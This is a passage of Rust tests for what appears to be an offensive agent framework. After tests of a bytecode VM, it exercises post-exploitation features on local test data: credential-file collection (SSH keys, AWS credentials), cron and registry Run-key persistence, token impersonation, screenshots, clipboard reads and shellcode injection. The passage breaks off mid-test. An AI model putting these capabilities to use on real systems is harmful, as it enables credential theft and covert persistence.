    let small = bc_run(&enc, serde_json::json!({"x": 5}), 0).unwrap();
    assert_eq!(small.value, VmValue::Str("small".into()));
    // Truthiness: Not on null/empty string/zero/empty array is true.
    let not_code = vec![OP_LOAD_PARAM, 0, 0, OP_NOT, OP_RETURN];
    let enc_not = bc_prog(vec![Constant::Str("v".into())], not_code, 100, 4, 0);
    assert_eq!(bc_run(&enc_not, serde_json::json!({"v": ""}), 0).unwrap().value, VmValue::Bool(true));
    assert_eq!(bc_run(&enc_not, serde_json::json!({"v": [1]}), 0).unwrap().value, VmValue::Bool(false));
    assert_eq!(bc_run(&enc_not, serde_json::json!({"v": 0}), 0).unwrap().value, VmValue::Bool(true));
    assert_eq!(bc_run(&enc_not, serde_json::json!({}), 0).unwrap().value, VmValue::Bool(true));
    // Object structural equality is key-order independent.
    let consts = vec![
        Constant::Num(1.0),
        Constant::Num(2.0),
        Constant::Str("a".into()),
        Constant::Str("b".into()),
    ];
    let code = vec![
        OP_PUSH_CONST, 2, 0, OP_PUSH_CONST, 0, 0, // a:1
        OP_PUSH_CONST, 3, 0, OP_PUSH_CONST, 1, 0, // b:2
        OP_MAKE_OBJECT, 2, 0,
        OP_PUSH_CONST, 3, 0, OP_PUSH_CONST, 1, 0, // b:2
        OP_PUSH_CONST, 2, 0, OP_PUSH_CONST, 0, 0, // a:1
        OP_MAKE_OBJECT, 2, 0,
        OP_EQ, OP_RETURN,
    ];
    let enc_eq = bc_prog(consts, code, 1000, 16, 0);
    assert_eq!(bc_run(&enc_eq, serde_json::json!({}), 0).unwrap().value, VmValue::Bool(true));
    // Array concat + index.
    let arr_code = vec![
        OP_PUSH_CONST, 0, 0, OP_MAKE_ARRAY, 1, 0,
        OP_PUSH_CONST, 1, 0, OP_MAKE_ARRAY, 1, 0,
        OP_ADD,
        OP_PUSH_CONST, 2, 0,
        OP_GET_INDEX,
        OP_RETURN,
    ];
    let enc_arr = bc_prog(
        vec![Constant::Num(7.0), Constant::Num(9.0), Constant::Num(1.0)],
        arr_code,
        1000,
        16,
        0,
    );
    assert_eq!(bc_run(&enc_arr, serde_json::json!({}), 0).unwrap().value, VmValue::Num(9.0));
}

#[test]
fn bytecode_vm_strings_unicode_locals_and_numeric_ops() {
    use crate::bytecode::*;
    // (s + "!") len in runes
    let code = vec![OP_LOAD_PARAM, 0, 0, OP_PUSH_CONST, 1, 0, OP_ADD, OP_LEN, OP_RETURN];
    let enc = bc_prog(vec![Constant::Str("s".into()), Constant::Str("!".into())], code, 100, 8, 0);
    assert_eq!(bc_run(&enc, serde_json::json!({"s": "hé"}), 0).unwrap().value, VmValue::Num(3.0));
    // String index by rune position.
    let code = vec![OP_LOAD_PARAM, 0, 0, OP_PUSH_CONST, 1, 0, OP_GET_INDEX, OP_RETURN];
    let enc = bc_prog(vec![Constant::Str("s".into()), Constant::Num(1.0)], code, 100, 8, 0);
    assert_eq!(bc_run(&enc, serde_json::json!({"s": "hé!"}), 0).unwrap().value, VmValue::Str("é".into()));
    // Locals + object field access on nested params; missing field yields null.
    let code = vec![
        OP_LOAD_PARAMS, OP_PUSH_CONST, 0, 0, OP_GET_INDEX, // params["a"]
        OP_GET_FIELD, 1, 0,                                 // .b (missing -> null)
        OP_NOT, OP_STORE_LOCAL, 0, OP_LOAD_LOCAL, 0, OP_RETURN,
    ];
    let enc_local = bc_prog(vec![Constant::Str("a".into()), Constant::Str("b".into())], code, 100, 8, 1);
    assert_eq!(
        bc_run(&enc_local, serde_json::json!({"a": {"c": 1}}), 0).unwrap().value,
        VmValue::Bool(true)
    );
    // Go math.Mod semantics: remainder keeps the dividend sign.
    let code = vec![OP_PUSH_CONST, 0, 0, OP_PUSH_CONST, 1, 0, OP_MOD, OP_RETURN];
    let enc_mod = bc_prog(vec![Constant::Num(-7.0), Constant::Num(3.0)], code, 100, 4, 0);
    assert_eq!(bc_run(&enc_mod, serde_json::json!({}), 0).unwrap().value, VmValue::Num(-1.0));
    // Negation + subtraction + comparison ordering.
    let code = vec![OP_PUSH_CONST, 0, 0, OP_NEG, OP_PUSH_CONST, 1, 0, OP_SUB, OP_RETURN];
    let enc_neg = bc_prog(vec![Constant::Num(2.5), Constant::Num(1.5)], code, 100, 4, 0);
    assert_eq!(bc_run(&enc_neg, serde_json::json!({}), 0).unwrap().value, VmValue::Num(-4.0));
    // Go's JSON params decode all numbers to f64; equality with constants holds
    // for integer-valued params.
    let code = vec![OP_LOAD_PARAM, 0, 0, OP_PUSH_CONST, 1, 0, OP_EQ, OP_RETURN];
    let enc_eq = bc_prog(vec![Constant::Str("n".into()), Constant::Num(3.0)], code, 100, 4, 0);
    assert_eq!(bc_run(&enc_eq, serde_json::json!({"n": 3}), 0).unwrap().value, VmValue::Bool(true));
}

#[test]
fn bytecode_vm_runtime_errors_and_invalid_modules() {
    use crate::bytecode::*;
    // Step limit: infinite loop.
    let enc = bc_prog(vec![], vec![OP_JMP, 0, 0], 10, 4, 0);
    assert!(bc_run(&enc, serde_json::json!({}), 0).unwrap_err().contains("step limit"));
    let enc = bc_prog(vec![], vec![OP_JMP, 0, 0], 100, 4, 0);
    assert!(bc_run(&enc, serde_json::json!({}), 5).unwrap_err().contains("step limit"));
    // Stack overflow.
    let enc = bc_prog(
        vec![Constant::Num(1.0)],
        vec![OP_PUSH_CONST, 0, 0, OP_PUSH_CONST, 0, 0, OP_PUSH_CONST, 0, 0, OP_RETURN],
        100,
        2,
        0,
    );
    assert!(bc_run(&enc, serde_json::json!({}), 0).unwrap_err().contains("stack"));
    // Division by zero.
    let enc = bc_prog(
        vec![Constant::Num(1.0), Constant::Num(0.0)],
        vec![OP_PUSH_CONST, 0, 0, OP_PUSH_CONST, 1, 0, OP_DIV, OP_RETURN],
        100,
        8,
        0,
    );
    assert!(bc_run(&enc, serde_json::json!({}), 0).unwrap_err().contains("division by zero"));
    // Duplicate object key.
    let enc = bc_prog(
        vec![Constant::Str("a".into()), Constant::Num(1.0)],
        vec![
            OP_PUSH_CONST, 0, 0, OP_PUSH_CONST, 1, 0, OP_PUSH_CONST, 0, 0, OP_PUSH_CONST, 1, 0,
            OP_MAKE_OBJECT, 2, 0, OP_RETURN,
        ],
        100,
        16,
        0,
    );
    assert!(bc_run(&enc, serde_json::json!({}), 0).unwrap_err().contains("duplicate object key"));
    // Array index out of range.
    let enc = bc_prog(
        vec![Constant::Num(1.0), Constant::Num(5.0)],
        vec![
            OP_PUSH_CONST, 0, 0, OP_MAKE_ARRAY, 1, 0, OP_PUSH_CONST, 1, 0, OP_GET_INDEX, OP_RETURN,
        ],
        100,
        8,
        0,
    );
    assert!(bc_run(&enc, serde_json::json!({}), 0).unwrap_err().contains("out of range"));
    // Stack underflow.
    let enc = bc_prog(vec![], vec![OP_POP], 100, 4, 0);
    assert!(bc_run(&enc, serde_json::json!({}), 0).unwrap_err().contains("underflow"));
    // Add type mismatch.
    let enc = bc_prog(
        vec![Constant::Num(1.0), Constant::Str("x".into())],
        vec![OP_PUSH_CONST, 0, 0, OP_PUSH_CONST, 1, 0, OP_ADD, OP_RETURN],
        100,
        8,
        0,
    );
    assert!(bc_run(&enc, serde_json::json!({}), 0).unwrap_err().contains("add expects"));
    // Field access on a non-object.
    let enc = bc_prog(
        vec![Constant::Num(1.0), Constant::Str("f".into())],
        vec![OP_PUSH_CONST, 0, 0, OP_PUSH_CONST, 1, 0, OP_GET_FIELD, 1, 0, OP_RETURN],
        100,
        8,
        0,
    );
    assert!(bc_run(&enc, serde_json::json!({}), 0).unwrap_err().contains("non-object"));

    // Decoder validation on raw bytes.
    let valid = bc_raw(&[Constant::Num(1.0)], &[OP_PUSH_CONST, 0, 0, OP_RETURN], 100, 4, 0);
    assert!(Program::decode(&valid).is_ok());
    let mut bad = valid.clone();
    bad[0] = b'X';
    assert!(Program::decode(&bad).unwrap_err().contains("bad magic"));
    let mut bad = valid.clone();
    bad.push(0);
    assert!(Program::decode(&bad).unwrap_err().contains("trailing"));
    let mut bad = valid.clone();
    bad[4] = 2;
    assert!(Program::decode(&bad).unwrap_err().contains("version"));
    let mut bad = valid.clone();
    bad[5] = 1;
    assert!(Program::decode(&bad).unwrap_err().contains("flags"));
    let bad_jump = bc_raw(&[], &[OP_JMP, 1, 0], 100, 4, 0);
    assert!(Program::decode(&bad_jump).unwrap_err().contains("boundary"));
    let bad_local = bc_raw(&[], &[OP_LOAD_LOCAL, 1], 100, 4, 1);
    assert!(Program::decode(&bad_local).unwrap_err().contains("local index"));
    let bad_const = bc_raw(&[Constant::Num(1.0)], &[OP_LOAD_PARAM, 0, 0, OP_RETURN], 100, 4, 0);
    assert!(Program::decode(&bad_const).unwrap_err().contains("requires a string constant"));
    let bad_idx = bc_raw(&[], &[OP_PUSH_CONST, 3, 0, OP_RETURN], 100, 4, 0);
    assert!(Program::decode(&bad_idx).unwrap_err().contains("const index"));
    let bad_op = bc_raw(&[], &[0xFE, OP_RETURN], 100, 4, 0);
    assert!(Program::decode(&bad_op).unwrap_err().contains("unknown opcode"));
    let bad_stack = bc_raw(&[], &[OP_NOP], 100, 0, 0);
    assert!(Program::decode(&bad_stack).unwrap_err().contains("max_stack"));
    let bad_steps = bc_raw(&[], &[OP_NOP], 0, 4, 0);
    assert!(Program::decode(&bad_steps).unwrap_err().contains("max_steps"));
    let mut trunc = valid.clone();
    trunc.truncate(10);
    assert!(Program::decode(&trunc).unwrap_err().contains("truncated"));
    let mut nan = vec![2u8; 9];
    nan[..8].copy_from_slice(&f64::NAN.to_le_bytes());
    let mut raw = Vec::new();
    raw.extend_from_slice(b"CSVM");
    raw.extend_from_slice(&[1u8, 0]);
    raw.extend_from_slice(&100u32.to_le_bytes());
    raw.extend_from_slice(&4u16.to_le_bytes());
    raw.push(0);
    raw.extend_from_slice(&1u16.to_le_bytes());
    raw.extend_from_slice(&2u32.to_le_bytes());
    raw.push(2);
    raw.extend_from_slice(&nan[..8]);
    raw.extend_from_slice(&[OP_RETURN, OP_RETURN]);
    assert!(Program::decode(&raw).unwrap_err().contains("non-finite"));
}

fn bc_field<'a>(st: &'a prost_types::Struct, key: &str) -> &'a prost_types::value::Kind {
    st.fields
        .get(key)
        .unwrap_or_else(|| panic!("missing field {key}"))
        .kind
        .as_ref()
        .unwrap()
}

#[tokio::test]
async fn bytecode_capability_execute_validate_and_errors() {
    use crate::bytecode::*;
    use prost::Message;
    // push 42; return
    let enc = bc_prog(vec![Constant::Num(42.0)], vec![OP_PUSH_CONST, 0, 0, OP_RETURN], 200_000, 8, 0);
    let enc_b64 = b64(&enc);
    let params = serde_json::json!({"bytecode_base64": enc_b64, "params": {"unused": 1}}).to_string();
    let res = crate::capability::execute("linux.bytecode", params.as_bytes())
        .await
        .expect("bytecode");
    assert_eq!(res.payload_type, "google.protobuf.Struct");
    let st = prost_types::Struct::decode(res.payload.as_slice()).unwrap();
    assert!(matches!(bc_field(&st, "supported"), prost_types::value::Kind::BoolValue(true)));
    assert!(matches!(bc_field(&st, "exec_unit"), prost_types::value::Kind::StringValue(s) if s == "bytecode_vm"));
    assert!(matches!(bc_field(&st, "vm_version"), prost_types::value::Kind::NumberValue(n) if *n == 1.0));
    assert!(matches!(bc_field(&st, "value"), prost_types::value::Kind::NumberValue(n) if *n == 42.0));
    assert!(matches!(bc_field(&st, "steps"), prost_types::value::Kind::NumberValue(n) if *n == 2.0));
    assert!(matches!(bc_field(&st, "max_steps"), prost_types::value::Kind::NumberValue(n) if *n == 200_000.0));
    assert!(matches!(bc_field(&st, "module_bytes"), prost_types::value::Kind::NumberValue(n) if *n == enc.len() as f64));
    assert!(matches!(bc_field(&st, "duration_ms"), prost_types::value::Kind::NumberValue(_)));
    // Alias works.
    let alias_params = serde_json::json!({"bytecode_base64": enc_b64}).to_string();
    assert!(crate::capability::execute("bytecode", alias_params.as_bytes()).await.is_ok());
    // A bytecode module loaded from a file path.
    let path = std::env::temp_dir().join(format!("cs-bytecode-{}.csb", std::process::id()));
    std::fs::write(&path, &enc).unwrap();
    let path_params = serde_json::json!({"path": path.to_string_lossy()}).to_string();
    let res = crate::capability::execute("linux.bytecode", path_params.as_bytes())
        .await
        .expect("path bytecode");
    let st = prost_types::Struct::decode(res.payload.as_slice()).unwrap();
    assert!(matches!(bc_field(&st, "value"), prost_types::value::Kind::NumberValue(n) if *n == 42.0));
    let missing = std::env::temp_dir().join("cs-bytecode-missing-file.csb");
    let err = crate::capability::execute(
        "linux.bytecode",
        serde_json::json!({"path": missing.to_string_lossy()}).to_string().as_bytes(),
    )
    .await
    .err()
    .expect("missing path");
    assert_eq!(err.code, pb::SemanticErrorCode::NotFound);
    let _ = std::fs::remove_file(&path);

    // Invalid parameter combinations map to INVALID_PARAMS.
    let both = serde_json::json!({"bytecode_base64": enc_b64, "path": "x"}).to_string();
    assert_eq!(
        crate::capability::execute("linux.bytecode", both.as_bytes()).await.err().unwrap().code,
        pb::SemanticErrorCode::InvalidParams
    );
    assert_eq!(
        crate::capability::execute("linux.bytecode", b"{}").await.err().unwrap().code,
        pb::SemanticErrorCode::InvalidParams
    );
    let badb64 = serde_json::json!({"bytecode_base64": "!!!"}).to_string();
    assert_eq!(
        crate::capability::execute("linux.bytecode", badb64.as_bytes()).await.err().unwrap().code,
        pb::SemanticErrorCode::InvalidParams
    );
    let badmod = serde_json::json!({"bytecode_base64": b64(b"not-a-module")}).to_string();
    assert_eq!(
        crate::capability::execute("linux.bytecode", badmod.as_bytes()).await.err().unwrap().code,
        pb::SemanticErrorCode::InvalidParams
    );
    let bad_params = serde_json::json!({"bytecode_base64": enc_b64, "params": [1, 2]}).to_string();
    assert_eq!(
        crate::capability::execute("linux.bytecode", bad_params.as_bytes()).await.err().unwrap().code,
        pb::SemanticErrorCode::InvalidParams
    );
    let big_steps = serde_json::json!({"bytecode_base64": enc_b64, "max_steps": 1_000_001}).to_string();
    assert_eq!(
        crate::capability::execute("linux.bytecode", big_steps.as_bytes()).await.err().unwrap().code,
        pb::SemanticErrorCode::InvalidParams
    );
    // Lowered max_steps hits the VM step limit at runtime -> INTERNAL (like Go).
    let low_steps = serde_json::json!({"bytecode_base64": enc_b64, "max_steps": 1}).to_string();
    assert_eq!(
        crate::capability::execute("linux.bytecode", low_steps.as_bytes()).await.err().unwrap().code,
        pb::SemanticErrorCode::Internal
    );
}

// ---------------------------------------------------------------------------
// Phase 3 batch 3: remaining post-exploitation capabilities
// ---------------------------------------------------------------------------

fn ext_num(st: &prost_types::Struct, key: &str) -> f64 {
    match bc_field(st, key) {
        prost_types::value::Kind::NumberValue(n) => *n,
        _ => panic!("field {key} is not a number"),
    }
}

fn ext_str(st: &prost_types::Struct, key: &str) -> String {
    match bc_field(st, key) {
        prost_types::value::Kind::StringValue(s) => s.clone(),
        _ => panic!("field {key} is not a string"),
    }
}

fn ext_bool(st: &prost_types::Struct, key: &str) -> bool {
    match bc_field(st, key) {
        prost_types::value::Kind::BoolValue(b) => *b,
        _ => panic!("field {key} is not a bool"),
    }
}

async fn ext_call(cap: &str, params: serde_json::Value) -> Result<prost_types::Struct, crate::capability::CapError> {
    let raw = params.to_string();
    let res = crate::capability::execute(cap, raw.as_bytes()).await?;
    assert_eq!(res.payload_type, "google.protobuf.Struct");
    Ok(prost_types::Struct::decode(res.payload.as_slice()).unwrap())
}

#[tokio::test]
async fn extras_cred_collect_and_persist_file_round_trip() {
    use prost::Message;
    let dir = std::env::temp_dir().join(format!("cs-extras-cred-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    let secret = dir.join("id_rsa_sample");
    std::fs::write(&secret, b"secret-data-123").unwrap();
    let secret_str = secret.to_string_lossy().to_string();
    let st = ext_call("linux.cred_collect", serde_json::json!({"path": secret_str, "max_bytes": 5}))
        .await
        .expect("cred_collect");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "kind"), "ssh_key");
    assert_eq!(ext_num(&st, "file_size"), 15.0);
    assert_eq!(ext_num(&st, "collected_bytes"), 5.0);
    assert!(ext_bool(&st, "truncated"));
    use sha2::Digest;
    let expect_sha = hex::encode(sha2::Sha256::digest(b"secre"));
    assert_eq!(ext_str(&st, "sha256"), expect_sha);
    assert_eq!(ext_str(&st, "encoding"), "base64");
    let content = base64::engine::general_purpose::STANDARD
        .decode(ext_str(&st, "content_base64"))
        .unwrap();
    assert_eq!(content, b"secre");

    // kind classification + full read without truncation
    let cloud = dir.join("aws_credentials");
    std::fs::write(&cloud, b"aws-key").unwrap();
    let st = ext_call("linux.cred_collect", serde_json::json!({"path": cloud.to_string_lossy()}))
        .await
        .unwrap();
    assert_eq!(ext_str(&st, "kind"), "cloud_token");
    assert!(!ext_bool(&st, "truncated"));
    assert_eq!(ext_num(&st, "collected_bytes"), 7.0);

    // Validation and error mapping.
    let err = ext_call("linux.cred_collect", serde_json::json!({})).await.err().unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let missing = dir.join("no-such-file");
    let err = ext_call("linux.cred_collect", serde_json::json!({"path": missing.to_string_lossy()}))
        .await
        .err()
        .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::NotFound);
    let err = ext_call("linux.cred_collect", serde_json::json!({"path": dir.to_string_lossy()}))
        .await
        .err()
        .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);

    // persist_install file / cron and persist_remove.
    let pf = dir.join("persist-file.sh");
    let pf_str = pf.to_string_lossy().to_string();
    let st = ext_call(
        "linux.persist_install",
        serde_json::json!({"mechanism": "file", "name": "unit", "path": pf_str, "command": "echo hi"}),
    )
    .await
    .expect("persist file");
    assert!(ext_bool(&st, "installed"));
    assert_eq!(ext_str(&st, "mechanism"), "file");
    assert_eq!(ext_num(&st, "size_bytes"), 7.0);
    assert_eq!(std::fs::read(&pf).unwrap(), b"echo hi\n");

    let pc = dir.join("persist-cron.sh");
    let pc_str = pc.to_string_lossy().to_string();
    let st = ext_call(
        "linux.persist_install",
        serde_json::json!({"mechanism": "cron", "name": "unit-cron", "path": pc_str, "command": "echo cron\n"}),
    )
    .await
    .expect("persist cron");
    assert_eq!(ext_str(&st, "mechanism"), "cron");
    assert_eq!(
        String::from_utf8(std::fs::read(&pc).unwrap()).unwrap(),
        "# cyberstrike-managed: unit-cron\necho cron\n"
    );

    let err = ext_call(
        "linux.persist_install",
        serde_json::json!({"mechanism": "bogus", "name": "n", "path": pf_str, "command": "c"}),
    )
    .await
    .err()
    .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = ext_call(
        "linux.persist_install",
        serde_json::json!({"mechanism": "file", "name": "n", "path": pf_str, "command": "  "}),
    )
    .await
    .err()
    .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);

    let st = ext_call("linux.persist_remove", serde_json::json!({"name": "unit", "path": pf_str}))
        .await
        .expect("persist remove");
    assert_eq!(ext_str(&st, "mechanism"), "file");
    assert!(ext_bool(&st, "existed"));
    assert!(ext_bool(&st, "removed"));
    assert!(!pf.exists());
    let st = ext_call("linux.persist_remove", serde_json::json!({"name": "unit", "path": pf_str}))
        .await
        .unwrap();
    assert!(!ext_bool(&st, "existed"));
    assert!(!ext_bool(&st, "removed"));
    let err = ext_call("linux.persist_remove", serde_json::json!({"name": "", "path": pf_str}))
        .await
        .err()
        .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);

    // run_key persistence is Windows-only: rejects with INVALID_PARAMS on other targets.
    #[cfg(not(windows))]
    {
        let err = ext_call(
            "linux.persist_install",
            serde_json::json!({"mechanism": "run_key", "name": "X", "path": "HKCU\\Software\\X", "command": "c"}),
        )
        .await
        .err()
        .unwrap();
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    }
    // Non-registry path on persist_remove with a registry-looking path is Windows-only too.
    #[cfg(not(windows))]
    {
        let err = ext_call("linux.persist_remove", serde_json::json!({"name": "X", "path": "HKLM\\Software\\X"}))
            .await
            .err()
            .unwrap();
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    }
    let _ = std::fs::remove_dir_all(&dir);
}

#[cfg(windows)]
#[tokio::test]
async fn extras_process_control_and_service_enum_windows() {
    use std::process::{Command, Stdio};
    // Validation.
    let err = ext_call("linux.process_control", serde_json::json!({"action": "explode", "pid": 1}))
        .await
        .err()
        .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = ext_call("linux.process_control", serde_json::json!({"action": "kill", "pid": 0}))
        .await
        .err()
        .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);

    let mut child = Command::new("cmd")
        .args(["/C", "ping", "-n", "30", "127.0.0.1"])
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .expect("spawn child");
    let pid = child.id() as i64;
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
    while std::time::Instant::now() < deadline {
        let st = ext_call("linux.process_control", serde_json::json!({"action": "suspend", "pid": pid}))
            .await
            .expect("suspend");
        if ext_bool(&st, "suspended") && ext_str(&st, "os") == "windows" {
            break;
        }
        std::thread::sleep(std::time::Duration::from_millis(50));
    }
    let st = ext_call("linux.process_control", serde_json::json!({"action": "resume", "pid": pid}))
        .await
        .expect("resume");
    assert!(ext_bool(&st, "resumed"));
    let st = ext_call("linux.process_control", serde_json::json!({"action": "force_kill", "pid": pid}))
        .await
        .expect("kill");
    assert!(ext_bool(&st, "terminated"));
    let _ = child.wait();

    let st = ext_call("linux.service_enum", serde_json::json!({}))
        .await
        .expect("service_enum");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "os"), "windows");
    let count = ext_num(&st, "count");
    assert!(count >= 0.0);
    match bc_field(&st, "services") {
        prost_types::value::Kind::ListValue(list) => {
            assert_eq!(list.values.len() as f64, count);
            for svc in &list.values {
                let s = match svc.kind.as_ref().unwrap() {
                    prost_types::value::Kind::StructValue(s) => s,
                    _ => panic!("service entry not a struct"),
                };
                assert!(!ext_str(s, "name").is_empty());
                assert!(!ext_str(s, "state").is_empty());
            }
        }
        _ => panic!("services not a list"),
    }
}

#[cfg(windows)]
#[tokio::test]
async fn extras_registry_write_delete_and_run_key_round_trip() {
    let sub = format!("CyberStrikeRustTest{}", std::process::id());
    let hive_path = format!("HKCU\\Software\\{sub}");

    let st = ext_call(
        "linux.registry_write",
        serde_json::json!({"hive": "HKCU", "path": format!("Software\\{sub}"), "name": "TestString", "value": "hello"}),
    )
    .await
    .expect("registry string write");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "hive"), "HKCU");
    assert_eq!(ext_str(&st, "path"), format!("Software\\{sub}"));
    assert_eq!(ext_str(&st, "value_type"), "string");
    assert_eq!(ext_num(&st, "value_bytes"), 5.0);
    assert!(!ext_bool(&st, "existed_before"));
    assert!(ext_bool(&st, "written"));
    assert!(ext_bool(&st, "verified"));

    let st = ext_call(
        "linux.registry_write",
        serde_json::json!({"hive": "HKCU", "path": format!("Software\\{sub}"), "name": "TestString", "value": "again"}),
    )
    .await
    .expect("registry overwrite");
    assert!(ext_bool(&st, "existed_before"));

    let st = ext_call(
        "linux.registry_write",
        serde_json::json!({"hive": "HKCU", "path": format!("Software\\{sub}"), "name": "TestDword", "value": "0x2a", "value_type": "dword"}),
    )
    .await
    .expect("registry dword write");
    assert!(ext_bool(&st, "verified"));
    let st = ext_call(
        "linux.registry_write",
        serde_json::json!({"hive": "HKCU", "path": format!("Software\\{sub}"), "name": "TestQword", "value": "1234567890123", "value_type": "qword"}),
    )
    .await
    .expect("registry qword write");
    assert!(ext_bool(&st, "verified"));
    let st = ext_call(
        "linux.registry_write",
        serde_json::json!({"hive": "HKCU", "path": format!("Software\\{sub}"), "name": "TestExpand", "value": "%SystemRoot%\\x", "value_type": "expand_string"}),
    )
    .await
    .expect("registry expand write");
    assert!(ext_bool(&st, "verified"));

    // Validation errors.
    for bad in [
        serde_json::json!({"hive": "HKXX", "path": "Software\\x", "name": "n", "value": "v"}),
        serde_json::json!({"hive": "HKCU", "path": "Software\\x", "name": "bad\\name", "value": "v"}),
        serde_json::json!({"hive": "HKCU", "path": "Software\\x", "name": "n", "value": "abc", "value_type": "dword"}),
        serde_json::json!({"hive": "HKCU", "path": "Software\\x", "name": "n", "value": "v", "value_type": "bogus"}),
    ] {
        let err = ext_call("linux.registry_write", bad).await.err().unwrap();
        assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    }

    let st = ext_call(
        "linux.registry_delete",
        serde_json::json!({"hive": "HKCU", "path": format!("Software\\{sub}\\Missing"), "name": "None"}),
    )
    .await
    .expect("registry delete missing key");
    assert!(!ext_bool(&st, "existed"));
    assert!(!ext_bool(&st, "removed"));
    assert!(ext_bool(&st, "verified_absent"));

    for name in ["TestString", "TestDword", "TestQword", "TestExpand"] {
        let st = ext_call(
            "linux.registry_delete",
            serde_json::json!({"hive": "HKCU", "path": format!("Software\\{sub}"), "name": name}),
        )
        .await
        .expect("registry delete");
        assert!(ext_bool(&st, "existed"), "value {name} should exist");
        assert!(ext_bool(&st, "removed"));
        assert!(ext_bool(&st, "verified_absent"));
    }
    let st = ext_call(
        "linux.registry_delete",
        serde_json::json!({"hive": "HKCU", "path": format!("Software\\{sub}"), "name": "TestString"}),
    )
    .await
    .expect("registry delete again");
    assert!(!ext_bool(&st, "existed"));
    assert!(!ext_bool(&st, "removed"));
    assert!(ext_bool(&st, "verified_absent"));

    // run_key persistence install/remove through the registry.
    let run_path = format!("{hive_path}\\Run");
    let st = ext_call(
        "linux.persist_install",
        serde_json::json!({"mechanism": "run_key", "name": "CyberStrikeTest", "path": run_path, "command": "cmd /c echo hi"}),
    )
    .await
    .expect("persist run_key");
    assert!(ext_bool(&st, "installed"));
    assert_eq!(ext_str(&st, "hive"), "HKCU");
    assert_eq!(ext_str(&st, "subkey"), format!("Software\\{sub}\\Run"));
    let st = ext_call(
        "linux.persist_remove",
        serde_json::json!({"name": "CyberStrikeTest", "path": run_path}),
    )
    .await
    .expect("persist run_key remove");
    assert_eq!(ext_str(&st, "mechanism"), "run_key");
    assert!(ext_bool(&st, "existed"));
    assert!(ext_bool(&st, "removed"));

    // Clean up the test registry subtree.
    let _ = std::process::Command::new("reg")
        .args(["delete", &hive_path, "/f"])
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .status();
}

#[cfg(windows)]
#[tokio::test]
async fn extras_token_enum_impersonate_and_screenshot_clipboard() {
    let st = ext_call("linux.token_enum", serde_json::json!({}))
        .await
        .expect("token_enum");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "os"), "windows");
    let sid = ext_str(&st, "user_sid");
    assert!(sid.starts_with("S-1-"), "sid={sid}");
    assert!(ext_num(&st, "privilege_count") >= 0.0);
    assert!(ext_num(&st, "group_count") >= 0.0);
    match bc_field(&st, "privileges") {
        prost_types::value::Kind::ListValue(_) => {}
        _ => panic!("privileges not a list"),
    }

    // revert is a no-op report.
    let st = ext_call("linux.token_impersonate", serde_json::json!({"action": "revert", "pid": 1}))
        .await
        .expect("impersonate revert");
    assert!(ext_bool(&st, "reverted"));
    assert!(!ext_bool(&st, "active"));
    let err = ext_call("linux.token_impersonate", serde_json::json!({"pid": 0})).await.err().unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = ext_call("linux.token_impersonate", serde_json::json!({"pid": 1, "action": "bogus"}))
        .await
        .err()
        .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    // One-shot impersonation of our own process token, auto-reverted before return.
    let own_pid = std::process::id() as i64;
    let st = ext_call("linux.token_impersonate", serde_json::json!({"pid": own_pid}))
        .await
        .expect("impersonate self");
    assert!(ext_bool(&st, "supported"));
    assert!(ext_bool(&st, "reverted"));
    assert!(ext_bool(&st, "auto_reverted"));
    assert!(ext_str(&st, "user_sid").starts_with("S-1-"));

    // Screenshot returns a real PNG (clamped and downscaled to <= max_width/height).
    let st = ext_call("linux.screenshot", serde_json::json!({"max_width": 160, "max_height": 120}))
        .await
        .expect("screenshot");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "format"), "png");
    let w = ext_num(&st, "width");
    let h = ext_num(&st, "height");
    assert!(w >= 1.0 && w <= 160.0, "width={w}");
    assert!(h >= 1.0 && h <= 120.0, "height={h}");
    assert!(ext_num(&st, "original_width") >= w);
    assert!(ext_num(&st, "original_height") >= h);
    let png = base64::engine::general_purpose::STANDARD
        .decode(ext_str(&st, "image_base64"))
        .expect("png base64");
    assert_eq!(png.len() as f64, ext_num(&st, "bytes"));
    assert!(png.starts_with(&[0x89, b'P', b'N', b'G', 0x0d, 0x0a, 0x1a, 0x0a]));

    // Clipboard validation + read-only get (never mutates the operator clipboard).
    let err = ext_call("linux.clipboard", serde_json::json!({"action": "bogus"})).await.err().unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let err = ext_call("linux.clipboard", serde_json::json!({"action": "set", "text": ""}))
        .await
        .err()
        .unwrap();
    assert_eq!(err.code, pb::SemanticErrorCode::InvalidParams);
    let st = ext_call("linux.clipboard", serde_json::json!({"action": "get"}))
        .await
        .expect("clipboard get");
    assert!(ext_bool(&st, "supported"));
    assert_eq!(ext_str(&st, "action"), "get");
    let _ = ext_str(&st, "text");
}

#[cfg(windows)]
#[tokio::test]
async fn extras_inject_ret_shellcode_and_validation() {
    let own_pid = std::process::id() as i64;
    let ret_shellcode = base64::engine::general_purpose::STANDARD.encode([0xC3u8]);
    let st = ext_call(
        "linux.inject",
        serde_json::json!({"pid": own_pid, "shellcode_base64": ret_shellcode, "timeout_ms": 3000}),
    )
    .await
    .expect("inject ret shellcode");
